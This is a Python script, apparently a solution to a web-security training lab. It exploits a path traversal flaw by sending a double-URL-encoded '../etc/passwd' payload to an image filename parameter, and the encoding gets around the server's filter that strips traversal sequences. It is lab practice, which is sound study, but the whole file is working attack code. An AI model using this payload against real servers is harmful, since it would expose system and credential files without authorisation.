# python path_traversal_solution_4.py -t https://0aad00a50339c96880bdb2f5004b00bd.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class PathTraversalExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def exploit(self):
        payload = '../../../../../../etc/passwd'
        url_encode_payload = urllib.parse.quote(payload, safe='').replace('.', '%2E')
        double_url_encode_payload = urllib.parse.quote(url_encode_payload, safe='')
        url = self.url + f'/image?filename={double_url_encode_payload}'
        print(f"[-] Debug {url}")
        res = self.session.get(url)
        return res.text

def main():
    parser = argparse.ArgumentParser(description="Lab: File path traversal, traversal sequences stripped with superfluous URL-decode")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = PathTraversalExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()